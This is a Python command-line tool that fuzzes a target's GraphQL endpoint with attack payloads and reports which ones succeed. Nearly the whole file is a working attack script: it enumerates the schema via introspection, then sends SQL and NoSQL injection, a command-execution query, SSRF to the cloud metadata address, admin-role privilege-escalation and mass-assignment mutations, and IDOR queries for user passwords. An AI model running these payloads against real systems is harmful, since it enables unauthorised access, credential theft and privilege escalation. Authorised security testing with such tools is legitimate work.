#!/usr/bin/env python3
"""
graphql_injection.py — GraphQL mutation fuzzing + injection via type confusion
Usage: python3 graphql_injection.py https://target.com/graphql --token TOKEN
"""

import sys
import json
import urllib.request
import urllib.error
import argparse

def gql(url, query, token="", variables=None):
    headers = {"Content-Type": "application/json", "User-Agent": "Mozilla/5.0"}
    if token:
        headers["Authorization"] = f"Bearer {token}"
    data = json.dumps({"query": query, "variables": variables or {}}).encode()
    req = urllib.request.Request(url, data=data, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return json.loads(resp.read())
    except urllib.error.HTTPError as e:
        return {"error": e.code, "body": e.read(200).decode("utf-8", errors="ignore")}
    except Exception as e:
        return {"error": str(e)[:100]}

# Injection payloads via GraphQL
INJECTION_PAYLOADS = [
    # SQL injection via string fields
    ("SQLi in search", '{ search(query: "\' OR 1=1--") { id } }'),
    ("SQLi in filter", '{ users(filter: "1=1 OR 1=1") { id } }'),
    # NoSQL injection
    ("NoSQLi", '{ users(filter: "{\"$ne\": null}") { id } }'),
    # Command injection via fields
    ("Cmd injection", '{ execute(cmd: "id") { output } }'),
    # SSRF via URL fields
    ("SSRF via URL", '{ fetch(url: "http://169.254.169.254/latest/meta-data/") { body } }'),
    # Type confusion — bypass auth
    ("Type confusion", '{ user(id: 1) { id role } }'),
    # Introspection bypass
    ("Introspection bypass", '{ __schema { types { name } } }'),
    # Mutation fuzzing — privilege escalation
    ("Privilege escalation", 'mutation { updateUser(id: 1, role: "admin") { id role } }'),
    ("Mass assignment", 'mutation { createUser(input: {role: "admin", admin: true}) { id } }'),
    # File upload via GraphQL
    ("File upload", 'mutation { uploadFile(file: "test.txt", content: "test") { url } }'),
    # IDOR via GraphQL
    ("IDOR", '{ user(id: 999) { id email password } }'),
    # Batch query abuse
    ("Batch abuse", '{ a: user(id:1){id} b: user(id:2){id} c: user(id:3){id} }'),
]

def main():
    parser = argparse.ArgumentParser(description="GraphQL injection tester")
    parser.add_argument("url")
    parser.add_argument("--token", default="")
    args = parser.parse_args()

    print(f"[*] GraphQL injection: {args.url}")
    print(f"{'='*70}")

    # First check introspection
    print("\n[*] Checking introspection...")
    intro = gql(args.url, "{ __schema { queryType { name } mutationType { name } } }", args.token)
    if "data" in intro and intro["data"].get("__schema"):
        schema = intro["data"]["__schema"]
        print(f"  [+] Query: {schema.get('queryType', {}).get('name', 'N/A')}")
        print(f"  [+] Mutation: {schema.get('mutationType', {}).get('name', 'N/A')}")

        # Get all types and fields
        full = gql(args.url, "{ __schema { types { name fields { name } } } }", args.token)
        if "data" in full:
            print(f"\n  [*] Available mutations:")
            for t in full["data"]["__schema"]["types"]:
                if t["name"] == schema.get("mutationType", {}).get("name"):
                    for f in t.get("fields", []):
                        print(f"    {f['name']}")

    # Test injection payloads
    print(f"\n{'='*70}")
    print("INJECTION PAYLOADS")
    print(f"{'='*70}")
    for name, query in INJECTION_PAYLOADS:
        result = gql(args.url, query, args.token)
        if "data" in result and result["data"]:
            print(f"  [+] {name}")
            print(f"      {json.dumps(result['data'])[:100]}")
        elif "error" in result and result.get("error") not in (400, 401, 403):
            print(f"  [!] {name}: error {result['error']}")
        else:
            print(f"  [-] {name}")

if __name__ == "__main__":
    main()